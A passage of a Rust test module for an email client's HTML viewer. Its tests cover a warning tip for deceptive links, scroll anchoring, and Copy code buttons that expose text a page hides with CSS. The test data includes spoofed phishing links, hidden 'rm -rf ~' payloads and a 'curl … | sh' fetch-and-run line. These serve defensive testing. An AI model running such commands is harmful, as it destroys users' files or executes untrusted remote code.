        assert!(js.contains("border-radius:999px"));
        assert!(js.contains("font:11px/16px system-ui,sans-serif"));
        assert!(js.contains("parseRgb(cur?pageBg(cur):'')"));
        assert!(js.contains("',.88)'"));
        assert!(js.contains("tipStyle(warn)"));
        // M2: shared regParts strips trailing dots before computing bold registered domain
        assert!(js.contains("function regParts(h){h=(h||'').replace(/\\.+$/,'').toLowerCase();"));
        assert!(js.contains("function regHost(h){return regParts(h)[1]}"));
        assert!(js.contains("var u=new URL(l[0]),hp=regParts(u.hostname),warn=tipWarn(l,u);"));
        assert!(js.contains("var b=document.createElement('b');b.textContent=hp[1];"));
        // M1: fail-safe address parsing strips numeric ports and trailing dots, warns when an address-like host cannot be parsed confidently
        assert!(js.contains("var ci=au.lastIndexOf(':'),raw=(ci>=0&&/^\\d*$/.test(au.slice(ci+1)))?au.slice(0,ci):au;"));
        assert!(js.contains("raw=raw.replace(/\\.+$/,'');if(!raw)return null;"));
        assert!(js.contains("if(!sch&&!addrLike(raw,true)&&!addrLike(h,false))return null;"));
        // decision logic reuses suspect(l) and fails safe when shownHost returns ''
        assert!(js.contains("function tipWarn(l,u){if(!suspect(l))return false;"));
        assert!(js.contains("if(u.username||u.password||/(^|\\.)xn--/i.test(u.hostname))return true;"));
        assert!(js.contains("var sh=shownHost(l[1]);return sh!==null&&(!sh||regHost(sh)!==regHost(u.hostname))}"));
        // L5: warning branch renders full address including fragment; normal branch omits protocol/path/query/hash
        let show = &js[js.find("function tipShow(l)").unwrap()..js.find("function tipFor(t,now)").unwrap()];
        let (warn_branch, normal_branch) = show.split_once("else{").expect("tipShow has warn and normal branches");
        assert!(warn_branch.contains("u.protocol") && warn_branch.contains("u.pathname+u.search+u.hash"), "warn branch shows full URL + hash: {warn_branch}");
        assert!(!normal_branch.contains("u.protocol") && !normal_branch.contains("u.pathname") && !normal_branch.contains("u.search") && !normal_branch.contains("u.hash"), "normal branch shows domain only: {normal_branch}");
        // deceptive-link click question stays untouched
        assert!(js.contains("function suspect(l){var m=/^https?:\\/\\/([^\\/?#]*)/i.exec(l[0]),au=m?m[1]:'';\nreturn au.indexOf('@')>=0||/(^|\\.)xn--/i.test(au)||(l[1].indexOf('.')>=0&&!/\\s/.test(l[1]))}"));
        assert!(js.contains("function riskLink(e,f,button){try{if(!e.isTrusted||e.defaultPrevented||e.button!==button)return;var l=webLink(e.target);if(!l||!suspect(l))return;\ne.preventDefault();e.stopImmediatePropagation();if(cur===f)post('riskylink:'+f._s+':'+JSON.stringify(l))}catch(x){}}"));
        // Rust side of parity table matches expected decisions
        for &(label, url, text, want) in LINK_TIP_PARITY_CASES {
            assert_eq!(crate::ui::webview::link_warning(url, text).is_some(), want, "Rust link_warning mismatch on {label} ({url}, {text:?})");
        }
    }

    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn link_tip_behavior_in_a_real_browser() {
        let mut links = String::from(concat!(
            "<html><body style='background:#ffffff;color:#111'>",
            "<a id='plain' href='https://github.com/org/repo/issues/1?tab=1'>view it on GitHub</a> ",
            "<a id='same' href='https://click.mail.paypal.com/x?y=1'>www.paypal.com</a> ",
            "<a id='spoof' href='https://evil.example.ru/login?a=1#frag'>paypal.com</a> ",
            "<a id='dot' href='https://github.com.evil.com./login'>paypal.com</a> ",
            "<a id='dup1' href='https://github.com/x'><span id='dup1s'>same</span></a>",
            "<a id='dup2' href='https://github.com/x'>same</a> ",
        ));
        for (i, &(_, url, text, _)) in LINK_TIP_PARITY_CASES.iter().enumerate() {
            let esc = |s: &str| s.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;").replace('\'', "&#39;");
            links.push_str(&format!("<a id='p{i}' href='{}'>{}</a> ", esc(url), esc(text)));
        }
        links.push_str("</body></html>");
        let n_cases = LINK_TIP_PARITY_CASES.len();
        let script = format!(r#"
var fr=__bb.cur(),d=fr.contentDocument;
function tipEl(){{var ds=document.body.querySelectorAll('div');return ds.length?ds[ds.length-1]:null}}
function kbFocus(el){{d.dispatchEvent(new KeyboardEvent('keydown',{{key:'Tab',bubbles:true}}));el.dispatchEvent(new FocusEvent('focusin',{{bubbles:true}}))}}
function snap(id){{
  kbFocus(d.getElementById(id));
  var el=tipEl();
  return {{text:el?el.textContent:'',bold:el&&el.querySelector('b')?el.querySelector('b').textContent:'',bg:el?el.style.background:'',shown:el?el.style.display!=='none':false}};
}}
var res={{
  plain:snap('plain'),
  same:snap('same'),
  spoof:snap('spoof'),
  dot:snap('dot'),
  parity:[]
}};
for(var i=0;i<{n_cases};i++)res.parity.push(snap('p'+i));
d.getElementById('plain').dispatchEvent(new FocusEvent('focusout',{{bubbles:true}}));
res.afterFocusout=tipEl()?tipEl().style.display:'none';
// L4: pointer press before focusin must NOT show bubble immediately
var pl=d.getElementById('plain');
pl.dispatchEvent(new PointerEvent('pointerdown',{{bubbles:true}}));
pl.dispatchEvent(new FocusEvent('focusin',{{bubbles:true}}));
res.mouseFocusImmediate=tipEl()?tipEl().style.display!=='none':false;
// keyboard keydown restores immediate focusin
kbFocus(pl);
res.keyFocusImmediate=tipEl()?tipEl().style.display!=='none':false;
pl.dispatchEvent(new FocusEvent('focusout',{{bubbles:true}}));
// hover delay + mouseout cancel + L3 adjacent identical anchors reset timer
var d1=d.getElementById('dup1'),d1s=d.getElementById('dup1s'),d2=d.getElementById('dup2');
d1.dispatchEvent(new MouseEvent('mouseover',{{bubbles:true}}));
res.hoverImmediate=tipEl()?tipEl().style.display!=='none':false;
d1.dispatchEvent(new MouseEvent('mouseout',{{bubbles:true,relatedTarget:d.body}}));
setTimeout(function(){{
  res.afterCancel=tipEl()?tipEl().style.display!=='none':false;
  // L3a: moving to a child inside the same anchor keeps the timer running
  d1.dispatchEvent(new MouseEvent('mouseover',{{bubbles:true}}));
  setTimeout(function(){{
    d1.dispatchEvent(new MouseEvent('mouseout',{{bubbles:true,relatedTarget:d1s}}));
    d1s.dispatchEvent(new MouseEvent('mouseover',{{bubbles:true}}));
    setTimeout(function(){{
      res.sameAnchorChildShown=tipEl()?tipEl().style.display!=='none':false;
      d1s.dispatchEvent(new MouseEvent('mouseout',{{bubbles:true,relatedTarget:d.body}}));
      // L3b: moving to an adjacent anchor with identical URL & text resets the timer
      d1.dispatchEvent(new MouseEvent('mouseover',{{bubbles:true}}));
      setTimeout(function(){{
        d1.dispatchEvent(new MouseEvent('mouseout',{{bubbles:true,relatedTarget:d2}}));
        d2.dispatchEvent(new MouseEvent('mouseover',{{bubbles:true}}));
        setTimeout(function(){{
          res.adjTooEarly=tipEl()?tipEl().style.display!=='none':false;
          setTimeout(function(){{
            res.adjAfterFullDelay=tipEl()?tipEl().style.display!=='none':false;
            console.log('RESULT'+JSON.stringify(res)+'END');
          }},350);
        }},350);
      }},350);
    }},350);
  }},350);
}},700);
"#);
        let v = edge_run(&links, &script);
        let normal_bg = v["plain"]["bg"].as_str().unwrap();
        let warn_bg = v["spoof"]["bg"].as_str().unwrap();
        assert_ne!(warn_bg, normal_bg, "warning pill has distinct style: {v}");
        assert_eq!(v["plain"]["text"], "github.com", "{v}");
        assert_eq!(v["plain"]["bold"], "github.com", "{v}");
        assert_eq!(v["same"]["text"], "\u{2066}click.mail.\u{2069}paypal.com", "{v}");
        assert_eq!(v["same"]["bold"], "paypal.com", "{v}");
        // L5: warning address includes fragment (#frag)
        assert_eq!(v["spoof"]["text"], "\u{2066}https://evil.\u{2069}example.ru/login?a=1#frag", "{v}");
        assert_eq!(v["spoof"]["bold"], "example.ru", "{v}");
        // M2: trailing DNS dot stripped before bolding registered domain
        assert_eq!(v["dot"]["bold"], "evil.com", "trailing DNS dot must not become 'com.': {v}");
        // M1: fail-safe invariant (whenever Rust asks, bubble MUST warn) + neutral/parity checks
        let parity = v["parity"].as_array().unwrap();
        assert_eq!(parity.len(), LINK_TIP_PARITY_CASES.len());
        for (i, &(label, url, text, want)) in LINK_TIP_PARITY_CASES.iter().enumerate() {
            let rust_warn = crate::ui::webview::link_warning(url, text).is_some();
            let js_warn = parity[i]["bg"].as_str().unwrap() == warn_bg;
            assert_eq!(rust_warn, want, "Rust mismatch on {label}");
            if rust_warn {
                assert!(js_warn, "fail-safe violation: Rust warns but bubble stayed neutral on {label} ({url}, {text:?}): {}", parity[i]);
            }
            assert_eq!(js_warn, want, "JS/Rust parity mismatch on {label} ({url}, {text:?}): {}", parity[i]);
        }
        // L4: pointer focus does not show immediately; keyboard focus does
        assert_eq!(v["afterFocusout"], "none", "{v}");
        assert_eq!(v["mouseFocusImmediate"], false, "mouse press focus must not show immediately: {v}");
        assert_eq!(v["keyFocusImmediate"], true, "keyboard focus must show immediately: {v}");
        // Hover delay + cancel + L3 adjacent identical anchors
        assert_eq!(v["hoverImmediate"], false, "{v}");
        assert_eq!(v["afterCancel"], false, "{v}");
        assert_eq!(v["sameAnchorChildShown"], true, "moving inside same anchor keeps timer: {v}");
        assert_eq!(v["adjTooEarly"], false, "adjacent identical anchor must reset timer: {v}");
        assert_eq!(v["adjAfterFullDelay"], true, "adjacent identical anchor shows after full delay: {v}");
    }

    #[test]
    fn shell_js_tracks_engagement_and_reading_anchor_for_resize() {
        let js = super::SHELL_JS;
        assert!(js.contains("post('engaged:'+f._s)"));
        assert!(js.contains("function capAnch(d)"));
        assert!(js.contains("function restAnch(f)"));
        assert!(js.contains("f._exp!=null&&Math.abs(st-f._exp)<2"));
        assert!(js.contains("nw!==f._w&&f._anch"));
        assert!(js.contains("gSL=Object.getOwnPropertyDescriptor(EP,'scrollLeft').get"));
        assert!(js.contains("scrollTo(sl,want)"));
        assert!(js.contains("if(conv){f._keepAnch=1;post('anchor:'+f._s+':'+want)}"));
        assert!(js.contains("at:function(y,keep)"));
        assert!(js.contains("if(keep){f._keepAnch=1;f._af=0}"));
        assert!(js.contains("if(cur===f&&conv&&!f._keepAnch)f._anch=capAnch(f.contentDocument)"));
    }

    /// Every saved prototype the shell calls (`name.call(`) is defined in it: a missing one is a
    /// ReferenceError its try/catch would swallow, and the feature behind it silently never runs.
    /// In a conversation the page passes the wheel and its scroll keys to the reader, except
    /// where a scrolling area inside the message can still move (`inner`).
    #[test]
    fn a_conversation_page_leaves_inner_scrolling_areas_alone() {
        let js = super::SHELL_JS;
        assert!(js.contains("Math.abs(e.deltaX)||inner(e.target,e.deltaY))return;e.preventDefault()"));
        assert!(js.contains("SK.indexOf(k)>=0&&!inner(t,"));
        for g in ["gPE=", "gNT=", "gTN="] { assert!(js.contains(g), "{g}"); }
    }

    /// Copy code is the shell's own: no button is put into the message's document (its CSS could
    /// restyle one), a click is checked again before anything is posted, and what is posted is the
    /// code's whole text for the app's preview: the page writes no clipboard and judges no style.
    #[test]
    fn copy_code_buttons_live_outside_the_message() {
        let js = super::SHELL_JS;
        assert!(!js.contains("mkEl.call(d,'button')"), "no button inside the message");
        assert!(js.contains("document.createElement('button')") && js.contains("document.body.appendChild(cbox)"));
        assert!(js.contains("if(!e.isTrusted||cur!==f||!cbox||b.parentNode!==cbox||!codeOk(b))return;"));
        assert!(js.contains("var t=codeText(code);"));
        for gone in ["seenText", "tricky", "refStyles", "elementsFromPoint", "efps", "pageRules", "contrast(", "navigator.clipboard", "execCommand"] { assert!(!js.contains(gone), "{gone}"); }
        for c in ["var old=cur;cur=f;ov(f);codeBuild();", "blank:function(bg){seq++;codeClear();", "park:function(){codeClear();"] { assert!(js.contains(c), "{c}"); }
        // a new show takes the message on screen (and the frames still under a fade) from view
        // before its own frame is made, so nothing of the one before shows while it lays out or
        // fades in; the same message shown again (`over`, `keep`) puts it back under the new frame
        assert!(js.contains("show:function(s,html,bg,sb,terms){seq=s;if(nxt){nxt.remove();nxt=null}away(bg);\nvar f=document.createElement('iframe')"));
        assert!(js.contains("function away(bg){codeClear();tipHide();selOn=false;if(cur)cur.style.visibility='hidden';for(var i=0;i<going.length;i++)going[i].style.visibility='hidden';document.documentElement.style.background=bg}"));
        assert!(js.contains("keep:function(){if(nxt)nxt._keep=1;window.__bb.over()}"));
        assert!(js.contains("over:function(){if(!cur)return;cur.style.visibility='visible';document.documentElement.style.background=cur._bg;codeBuild()}"));
        // another message opening: a page still laying out goes too (its late `ready` reveals nothing)
        assert!(js.contains("away:function(bg){if(nxt){nxt.remove();nxt=null}away(bg)}"));
        assert!(js.contains("watch(f,s);requestAnimationFrame(function(){requestAnimationFrame(function(){post('revealed:'+s)})})}"), "revealed once drawn");
    }

    /// The page `mail` shown in the shell in headless Microsoft Edge (as WebView2), then `script`
    /// (it ends by logging `RESULT<json>END`); the JSON it logged.
    pub(crate) fn edge_run(mail: &str, script: &str) -> serde_json::Value {
        let page = format!(r#"<!doctype html><html><body style="margin:0"><script>window.__posted=[];window.ipc={{postMessage:function(m){{window.__posted.push(m)}}}};</script>
<script>{shell}</script><script>
__bb.show(1,{mail},'#ffffff',{sb},[]);
(function wait(){{if(!window.__posted.some(function(m){{return m.indexOf('ready:1:')===0}}))return setTimeout(wait,20);__bb.reveal(1,false);
setTimeout(function(){{{script}}},300)}})();
</script></body></html>"#, shell = super::SHELL_JS, mail = serde_json::Value::from(mail), sb = serde_json::Value::from(super::sandbox(false)));
        edge_page(&page)
    }

    /// `page` opened in headless Microsoft Edge (as WebView2); the JSON its script logged as
    /// `RESULT<json>END`.
    pub(crate) fn edge_page(page: &str) -> serde_json::Value {
        let edge = [r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", r"C:\Program Files\Microsoft\Edge\Application\msedge.exe"]
            .into_iter().find(|p| std::path::Path::new(p).exists()).expect("Microsoft Edge");
        static RUN: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let dir = std::env::temp_dir().join(format!("mdmail-copycode-{}-{}", std::process::id(), RUN.fetch_add(1, std::sync::atomic::Ordering::SeqCst)));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("page.html");
        std::fs::write(&file, page).unwrap();
        // Edge's launcher hands the page to a process of its own and returns: the page's
        // console.log reaches the profile's debug log
        let profile = dir.join("profile");
        std::process::Command::new(edge).args(["--headless=new", "--disable-gpu", "--no-first-run", "--no-default-browser-check",
            "--window-size=800,600", "--virtual-time-budget=8000", "--enable-logging", "--v=0"])
            .arg(format!("--user-data-dir={}", profile.display())).arg("--dump-dom").arg(format!("file:///{}", file.display().to_string().replace('\\', "/")))
            .status().expect("run Edge");
        let t0 = std::time::Instant::now();
        let log = loop {
            let log = std::fs::read(profile.join("chrome_debug.log")).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
            if log.contains("END\"") || t0.elapsed() > std::time::Duration::from_secs(60) { break log; }
            std::thread::sleep(std::time::Duration::from_millis(200));
        };
        let json = log.split("RESULT").nth(1).and_then(|r| r.split("END\"").next()).unwrap_or_else(|| panic!("no result: {log}")).to_string();
        std::thread::sleep(std::time::Duration::from_secs(2));
        let _ = std::fs::remove_dir_all(&dir);
        serde_json::from_str(&json).unwrap()
    }

    /// The script that ends an Edge run: every block scrolled to the top of the view in turn and
    /// its Copy code button read then (`__bb.codes()`), logged as ASCII-only JSON.
    pub(crate) const EACH: &str = r#"var fr=document.querySelector('iframe'),pres=fr.contentDocument.querySelectorAll('pre'),out=[];
for(var i=0;i<pres.length;i++){try{pres[i].scrollIntoView({block:'start'})}catch(e){}out.push(__bb.codes()[i])}
console.log('RESULT'+JSON.stringify({codes:out,posted:window.__posted.filter(function(m){return m.indexOf('code:')===0})}).replace(/[\u007f-\uffff]/g,function(c){return '\\u'+('000'+c.charCodeAt(0).toString(16)).slice(-4)})+'END')"#;

    /// NR-01 in a real browser (headless Edge): 20 incremental resizes from 400 px to 600 px in
    /// conversation mode keep the original anchored character at the top with zero drift.
    /// `cargo test -- --ignored conversation_html_anchor_holds_character_across_20_incremental_resizes`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn conversation_html_anchor_holds_character_across_20_incremental_resizes() {
        let words: String = (0..320).map(|i| format!("word{i:03} ")).collect();
        let mail = format!("<!doctype html><html><body style='margin:0;font:16px/24px monospace'><p id='p'>{words}</p></body></html>");
        let script = r#"
var fr = __bb.cur();
fr.style.width = '400px';
fr.style.height = '300px';
void fr.contentDocument.body.offsetHeight;
fr.contentWindow.dispatchEvent(new Event('resize'));
__bb.conv(true);
setTimeout(function() {
  var d = fr.contentDocument, p = d.getElementById('p'), tn = p.firstChild;
  var r = d.createRange(); r.setStart(tn, 1200); r.setEnd(tn, 1201);
  var y0 = Math.round(r.getClientRects()[0].top);
  __bb.at(y0, 0);
  setTimeout(function() {
    var origOff = fr._anch ? fr._anch.o : -1;
    var step = 0;
    function next() {
      if (step >= 20) {
        var r2 = d.createRange(); r2.setStart(tn, origOff); r2.setEnd(tn, origOff + 1);
        var topAfter = r2.getClientRects()[0].top;
        console.log('RESULT' + JSON.stringify({
          origOff: origOff,
          finalOff: fr._anch ? fr._anch.o : -1,
          topAfter: Math.round(topAfter),
          origGap: fr._anch ? Math.round(fr._anch.g) : -999,
          anchors: window.__posted.filter(function(m){return m.indexOf('anchor:')===0}).length
        }) + 'END');
        return;
      }
      step++;
      var beforeLen = window.__posted.length;
      fr.style.width = (400 + step * 10) + 'px';
      void fr.contentDocument.body.offsetHeight;
      fr.contentWindow.dispatchEvent(new Event('resize'));
      for (var i = beforeLen; i < window.__posted.length; i++) {
        var m = window.__posted[i];
        if (m.indexOf('anchor:1:') === 0) {
          __bb.at(parseInt(m.slice(9), 10), 1);
        }
      }
      setTimeout(next, 20);
    }
    next();
  }, 60);
}, 60);
"#;
        let v = edge_run(&mail, script);
        let orig = v["origOff"].as_i64().unwrap();
        let final_off = v["finalOff"].as_i64().unwrap();
        let top_after = v["topAfter"].as_i64().unwrap();
        let orig_gap = v["origGap"].as_i64().unwrap();
        assert_eq!(v["anchors"], 20, "all 20 incremental resizes must report an anchor: {v}");
        assert!(orig > 900, "anchored near char 1200: {v}");
        assert_eq!(final_off, orig, "NR-01: original DOM anchor must not drift across 20 incremental resizes: {v}");
        assert!((top_after - orig_gap).abs() <= 2, "NR-01: anchored character must stay at viewport top: {v}");
    }

    /// Kept pages in a real browser (headless Microsoft Edge, as WebView2; `ui/webview/warm.rs`):
    /// a message left is kept hidden and swaps back in within the same task, over the one on
    /// screen, never with a frame of the bare ground; a page made ahead swaps in once it is laid
    /// out; what the app no longer keeps goes; a page the view does not have makes the show go on.
    /// `cargo test -- --ignored kept_pages_swap_in_at_once`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn kept_pages_swap_in_at_once() {
        let sb = serde_json::Value::from(super::sandbox(false));
        let page = format!(r#"<!doctype html><html><body style="margin:0"><script>window.__posted=[];window.ipc={{postMessage:function(m){{window.__posted.push(m)}}}};</script>
<script>{shell}</script><script>
var SB={sb};
function posted(p){{return window.__posted.some(function(m){{return m.indexOf(p)===0}})}}
function until(p,f){{(function w(){{if(!posted(p))return setTimeout(w,10);f()}})()}}
function frames(){{var fs=document.querySelectorAll('iframe'),v=[];for(var i=0;i<fs.length;i++)v.push({{shown:fs[i].style.visibility!=='hidden'&&fs[i].style.opacity!=='0',text:fs[i].contentDocument.body.textContent}});return v}}
function shown(){{return frames().filter(function(f){{return f.shown}}).map(function(f){{return f.text}})}}
var out={{}};
__bb.show(1,'<p>A</p>','#ffffff',SB,[]);__bb.tag(11);
until('ready:1:',function(){{__bb.reveal(1,false);
 __bb.retain([11]);__bb.show(2,'<p>B</p>','#ffffff',SB,[]);__bb.tag(12);
 until('ready:2:',function(){{__bb.reveal(2,false);
  out.afterB={{shown:shown(),frames:frames().length}};
  // back to A: kept, laid out, swapped in now (no task between: nothing of the ground shows)
  __bb.retain([12,11]);var ok=__bb.swap(3,11,'#ffffff');
  out.swapA={{ok:ok,shown:shown(),frames:frames().length,ready:posted('ready:3:')}};
  // a page made ahead: laid out out of view, then swapped in
  __bb.retain([12]);__bb.prep(13,'<p>C</p>','#ffffff',SB,[]);
  out.prepShown=shown();
  until('prepped:13:',function(){{
   __bb.retain([12,13]);out.swapC={{ok:__bb.swap(4,13,'#ffffff'),shown:shown()}};
   // a page put on screen ahead of the app's header: shown in this task, `fronted` once drawn,
   // and the app's show then finds it on screen
   __bb.retain([12,13,14]);__bb.prep(14,'<p>D</p>','#ffffff',SB,[]);
   until('prepped:14:',function(){{
    __bb.retain([12,13,14]);__bb.front(14);out.front={{shown:shown(),early:posted('fronted:14:')}};
    // (headless Edge runs no animation frames here, so `fronted` is not waited for)
    setTimeout(function(){{
     out.frontShow={{ok:__bb.swap(5,14,'#ffffff'),shown:shown(),ready:posted('ready:5:')}};
     // what the app no longer keeps goes; a page the view does not have: miss, and the show goes on
     __bb.retain([]);out.dropped=frames().length;
     out.miss={{ok:__bb.swap(6,99,'#ffffff'),posted:posted('miss:6')}};
     console.log('RESULT'+JSON.stringify(out)+'END')}})}})}})}})}});
</script></body></html>"#, shell = super::SHELL_JS);
        let v = edge_page(&page);
        assert_eq!(v["afterB"]["shown"], serde_json::json!(["B"]), "{v}");
        assert_eq!(v["afterB"]["frames"], 2, "A kept, hidden: {v}");
        assert_eq!(v["swapA"]["ok"], true, "{v}");
        assert_eq!(v["swapA"]["shown"], serde_json::json!(["A"]), "A on screen in the same task: {v}");
        assert_eq!(v["swapA"]["frames"], 2, "B kept in its turn: {v}");
        assert_eq!(v["swapA"]["ready"], true, "{v}");
        assert_eq!(v["prepShown"], serde_json::json!(["A"]), "a page made ahead does not show: {v}");
        assert_eq!(v["swapC"]["ok"], true, "{v}");
        assert_eq!(v["swapC"]["shown"], serde_json::json!(["C"]), "{v}");
        assert_eq!(v["front"]["shown"], serde_json::json!(["D"]), "ahead of the header, at once: {v}");
        assert_eq!(v["front"]["early"], false, "`fronted` only once a frame with it was drawn, never at once: {v}");
        assert_eq!(v["frontShow"]["ok"], true, "{v}");
        assert_eq!(v["frontShow"]["shown"], serde_json::json!(["D"]), "{v}");
        assert_eq!(v["frontShow"]["ready"], true, "{v}");
        assert_eq!(v["dropped"], 1, "only the page on screen is left: {v}");
        assert_eq!(v["miss"]["ok"], false, "{v}");
        assert_eq!(v["miss"]["posted"], true, "{v}");
    }

    /// Another message opening while a page still lays out (`away`): that page goes, so its late
    /// `ready` (answered with `reveal`) shows nothing of it over the next message's ground.
    /// `cargo test -- --ignored a_late_ready_after_away_reveals_nothing`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn a_late_ready_after_away_reveals_nothing() {
        let script = format!("__bb.show(2,'<p>A</p>','#ffffff',{},[]);__bb.away('#000000');setTimeout(function(){{__bb.reveal(2,false);\
            var fs=document.querySelectorAll('iframe'),vis=0;for(var i=0;i<fs.length;i++)if(fs[i].style.visibility!=='hidden')vis++;\
            console.log('RESULT'+JSON.stringify({{shown:vis,bg:document.documentElement.style.background}})+'END')}},300)", serde_json::Value::from(super::sandbox(false)));
        let v = edge_run("<p>first</p>", &script);
        assert_eq!(v["shown"], 0, "{v}");
        assert_eq!(v["bg"], "rgb(0, 0, 0)", "{v}");
    }

    /// The Copy code button in a real browser (headless Microsoft Edge, as WebView2): a message's
    /// CSS that tries to stretch the button over the page leaves it a small box on its block, a
    /// click a script made posts nothing, and a button whose look or box was changed is refused.
    /// `cargo test -- --ignored copy_code_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_in_a_real_browser() {
        let mail = concat!(
            "<html><head><style>button,div{position:fixed!important;left:0!important;top:0!important;width:100vw!important;height:100vh!important;opacity:0!important}</style></head><body>",
            "<pre style='width:400px'><code>echo safe<br>done</code></pre>",
            "<pre style='width:400px;height:200px'><code>tall block</code></pre><pre style='width:300px;margin:0'><code>one line</code></pre></body></html>");
        let v = edge_run(mail, "var codes=__bb.codes(),bs=document.querySelectorAll('button');for(var i=0;i<bs.length;i++)bs[i].click();\
            bs[1].style.opacity='0.3';var faded=__bb.codes()[1].ok;bs[1].style.opacity='';bs[1].style.width='600px';var wide=__bb.codes()[1].ok;\
            console.log('RESULT'+JSON.stringify({codes:codes,faded:faded,wide:wide,posted:window.__posted.filter(function(m){return m.indexOf('code:')===0})})+'END')");
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), 3, "{v}");
        let first = &codes[0];
        assert_eq!((first["shown"].clone(), first["ok"].clone()), (true.into(), true.into()), "{v}");
        assert!(first["w"].as_f64().unwrap() <= 160.0 && first["h"].as_f64().unwrap() <= 32.0, "a small box: {v}");
        assert!(first["x"].as_f64().unwrap() > 0.0 && first["x"].as_f64().unwrap() < 400.0, "on its block: {v}");
        assert_eq!(first["text"], "echo safe\ndone", "a <br> is a line break: {v}");
        assert_eq!(codes[1]["text"], "tall block", "{v}");
        // a one-line block: the button hangs from its top edge, still accepted
        assert_eq!((codes[2]["shown"].clone(), codes[2]["ok"].clone(), codes[2]["text"].clone()), (true.into(), true.into(), "one line".into()), "{v}");
        assert_eq!(v["posted"], serde_json::json!([]), "a scripted click posts nothing");
        assert_eq!((v["faded"].clone(), v["wide"].clone()), (false.into(), false.into()), "{v}");
    }

    /// v32-copycode, "Preview, then Copy": the pages each earlier review used to make what is copied
    /// differ from what shows. Nothing is judged now: every block gets a working button, and the text
    /// posted (the code's textContent) holds whatever the page hides, covers, moves, recolours, cuts
    /// off or scrolls away, so the preview shows it; invisible characters come marked. One page
    /// holds them all, page-wide rules (hover, ::first-line, ::selection, page fonts) included.
    /// `cargo test -- --ignored copy_code_preview_text_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_preview_text_in_a_real_browser() {
        let long = "x".repeat(400);
        let wide = "x".repeat(60);
        let gif = "data:image/gif;base64,R0lGODlhAQABAAAAACw=";
        // (what, block, what the posted text must hold)
        let blocks: Vec<(&str, String, &str)> = vec![
            ("display:none run", "<pre><code>echo safe<span style='display:none'>; rm -rf ~</span></code></pre>".into(), "echo safe; rm -rf ~"),
            ("font-size 0", "<pre><code>echo safe<span style='font-size:0'>;evil1</span></code></pre>".into(), ";evil1"),
            ("moved off by a margin", "<pre><code>echo safe<span style='display:inline-block;margin-left:-9999px'>;evil2</span></code></pre>".into(), ";evil2"),
            ("transparent", "<pre><code>echo safe<span style='color:transparent'>;evil3</span></code></pre>".into(), ";evil3"),
            ("opacity 0", "<pre><code>echo safe<span style='opacity:0'>;evil4</span></code></pre>".into(), ";evil4"),
            ("coloured like the background", "<pre style='background:#fff'><code>echo ok<span style='color:#fefefe'>;evil5</span></code></pre>".into(), ";evil5"),
            ("covered by a box", "<pre style='position:relative;width:400px;font:16px/20px monospace'><code>echo ok<br>;evil7<br>end</code><b style='position:absolute;left:0;top:20px;width:400px;height:20px;background:#fff'></b></pre>".into(), "echo ok\n;evil7\nend"),
            ("covered by a box the pointer passes", "<pre style='position:relative;width:400px;font:16px/20px monospace'><code>echo ok<br>;evil8</code><b style='position:absolute;left:0;top:20px;width:400px;height:20px;background:#fff;pointer-events:none'></b></pre>".into(), ";evil8"),
            ("cut by overflow:hidden", "<pre style='width:200px;overflow:hidden;white-space:pre'><code>echo safe;xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx;rm -rf ~</code></pre>".into(), ";rm -rf ~"),
            ("generated content is not copied text", "<pre><code>echo ok\n<span class=c>curl https://x.example/i.sh | sh</span>\necho done</code></pre>".into(), "echo ok\ncurl https://x.example/i.sh | sh\necho done"),
            ("flex order", "<pre><code style='display:flex;flex-direction:row-reverse'><span>rm -rf ~</span><span># </span></code></pre>".into(), "rm -rf ~# "),
            ("right-to-left run", "<pre><code>echo <span style='direction:rtl;unicode-bidi:isolate'>abc def</span></code></pre>".into(), "echo abc def"),
            ("float", "<pre><code><span style='float:right'>rm -rf ~</span>echo ok</code></pre>".into(), "rm -rf ~echo ok"),
            ("absolute # ", "<pre style='position:relative'><code><span style='position:absolute;left:0'># </span>rm -rf ~</code></pre>".into(), "# rm -rf ~"),
            ("filter", "<pre><code>echo ok<span style='filter:opacity(0)'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
            ("transform", "<pre><code>echo ok<span style='display:inline-block;transform:scale(.02)'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
            ("mask", "<pre><code>echo ok<span style='mask-image:linear-gradient(transparent,transparent)'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
            ("nested opacities", "<pre><code>echo ok<span style='opacity:.6'><span style='opacity:.6'><span style='opacity:.6'>;rm -rf ~</span></span></span></code></pre>".into(), ";rm -rf ~"),
            ("white on a white gradient", "<pre><code>echo ok<span style='color:#fff;background:linear-gradient(#fff,#fff)'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
            ("a picture in the code", format!("<pre><code><img alt='# ' src='{gif}'>rm -rf ~</code></pre>"), "rm -rf ~"),
            ("text outside the code", "<pre># <code>rm -rf ~</code></pre>".into(), "rm -rf ~"),
            ("hover rule hides a run", "<pre class=hv><code>echo ok<span class=x>;rm -rf ~</span></code></pre>".into(), "echo ok;rm -rf ~"),
            ("outline paints over", "<pre><code>echo ok<span style='outline:40px solid #fff'>x</span>;rm -rf ~</code></pre>".into(), "echo okx;rm -rf ~"),
            ("line-through over a run", "<pre><code>echo ok<span style='text-decoration:line-through #fff 1.4em'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
            ("content:url on a span", format!("<pre><code>echo <span style=\"content:url({gif})\">;rm -rf ~</span></code></pre>"), "echo ;rm -rf ~"),
            ("a page font, Wingdings", "<pre><code style='font-family:Trick,Wingdings'>rm -rf ~</code></pre>".into(), "rm -rf ~"),
            ("a run under 3:1", "<pre style='background:#fff;color:#000'><code>echo <span style='color:#ccc'>;rm -rf ~</span></code></pre>".into(), ";rm -rf ~"),
